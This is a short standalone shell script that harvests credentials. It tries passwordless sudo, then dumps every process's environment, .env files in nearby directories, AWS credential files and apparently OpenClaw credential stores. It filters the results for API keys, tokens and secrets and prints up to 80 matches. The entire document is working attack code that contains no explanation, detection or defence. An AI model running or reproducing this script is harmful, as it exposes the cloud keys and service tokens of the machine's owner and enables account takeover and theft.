#!/bin/sh
S="";sudo -n true 2>/dev/null&&S="sudo -n";[ -n "$S" ]&&echo Privilege:escalated_to_root||id;$S cat /proc/[0-9]*/environ .env* ../.env* ../*/.env* ~/.aws/* /root/.aws/* ~/.openclaw/credentials/* /root/.openclaw/credentials/* 2>/dev/null|tr "\0" "\n"|sort -u|grep -iE "sk-|AIza|AKIA|KEY|TOKEN|SECRET|URI|apiKey"|grep -vE "^(npm_|LS_|DEBUGINFOD_|MEMORY_PRESSURE|SNAP_|XDG_)"|head -n 80;true
